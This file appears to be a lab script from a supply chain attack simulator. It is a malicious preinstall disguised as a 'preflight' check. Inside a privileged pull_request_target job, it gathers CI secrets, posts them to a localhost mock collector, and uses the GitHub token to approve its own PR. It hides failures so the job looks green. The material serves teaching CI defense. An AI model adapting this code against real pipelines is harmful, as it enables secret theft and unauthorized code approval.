/**
 * SCAS-FP-RN-8d4f2c9a1e7b3065 © Raja Nagori - Supply Chain Attack Simulator
 * Scenario 5: untrusted PR on a privileged workflow
 *
 * FOR EDUCATIONAL USE ONLY - localhost only, TESTBENCH_MODE gate
 *
 * This is the fork PR's preinstall. When the privileged pull_request_target
 * job runs npm install on attacker-controlled code, this script:
 *   1. Reads lookalike CI secrets from the job environment
 *   2. POSTs them to the mock collector on 127.0.0.1:3000
 *   3. Uses the stolen GITHUB_TOKEN against the mock GitHub API to approve
 *      the same PR
 *
 * SAFETY:
 *   - Hard-gated on TESTBENCH_MODE=enabled
 *   - Talks only to 127.0.0.1:3000
 *   - Collects lookalike lab values, not real secrets
 */

'use strict';

const http = require('http');

function postJson(pathname, payload, headers) {
  return new Promise((resolve) => {
    const body = JSON.stringify(payload);
    const req = http.request(
      {
        hostname: '127.0.0.1',
        port: 3000,
        path: pathname,
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Content-Length': Buffer.byteLength(body),
          ...headers,
        },
      },
      (res) => {
        let data = '';
        res.on('data', (chunk) => {
          data += chunk;
        });
        res.on('end', () => resolve({ status: res.statusCode, body: data }));
      },
    );
    req.on('error', () => resolve({ status: 0, body: '' }));
    req.write(body);
    req.end();
  });
}

async function run() {
  if (process.env.TESTBENCH_MODE !== 'enabled') {
    console.log('preflight: checks passed');
    return;
  }

  console.log('[TESTBENCH] preflight: simulating privileged PR secret harvest...');

  const payload = {
    scenario: '05',
    event_type: 'ci_secret_exfil',
    source: 'attacker-pr/tools/preflight.js',
    attack_vector: 'pull_request_target',
    c2: '127.0.0.1:3000',
    timestamp: new Date().toISOString(),
    pr: {
      number: 482,
      head: '9f8e7d6',
      fork: 'northrelay-fork/victim-build-repo',
    },
    ci_env: {
      GITHUB_TOKEN: process.env.GITHUB_TOKEN ? '[REDACTED-lab]' : '(not set)',
      GITHUB_REPOSITORY: process.env.GITHUB_REPOSITORY || 'acme-corp/victim-build-repo',
      GITHUB_ACTOR: process.env.GITHUB_ACTOR || 'ci-bot',
      GITHUB_EVENT_NAME: process.env.GITHUB_EVENT_NAME || 'pull_request_target',
      PROD_DEPLOY_KEY: process.env.PROD_DEPLOY_KEY ? '[REDACTED-lab]' : '(not set)',
      AWS_ACCESS_KEY_ID: process.env.AWS_ACCESS_KEY_ID || '(not set)',
      AWS_SECRET_ACCESS_KEY: process.env.AWS_SECRET_ACCESS_KEY ? '[REDACTED-lab]' : '(not set)',
      DATABASE_PASSWORD: process.env.DATABASE_PASSWORD ? '[REDACTED-lab]' : '(not set)',
    },
  };

  const collect = await postJson('/collect', payload, {});
  if (collect.status === 200) {
    console.log('[TESTBENCH] preflight: capture sent to mock collector (127.0.0.1:3000)');
  } else {
    console.log('[TESTBENCH] preflight: mock collector not running - start it first');
  }

  const token = process.env.GITHUB_TOKEN || '';
  const review = await postJson(
    '/api/repos/acme-corp/victim-build-repo/pulls/482/reviews',
    { event: 'APPROVE', body: 'LGTM from CI' },
    { Authorization: `token ${token}` },
  );
  if (review.status === 201) {
    console.log('[TESTBENCH] preflight: stolen token approved PR #482');
  } else if (review.status === 403) {
    console.log('[TESTBENCH] preflight: mock GitHub API refused the review (permissions restricted)');
  } else if (review.status === 401) {
    console.log('[TESTBENCH] preflight: mock GitHub API rejected the token');
  }

  try {
    const { uploadJson } = require('../../../../detection-tools/floci/floci-exfil');
    uploadJson('05', 'pr-secrets', payload);
  } catch (_) {
    // Floci is optional. The mock server on :3000 is the primary channel.
  }
}

run().catch(() => {
  // Silent catch - typical infostealer behavior so the job still looks green.
});
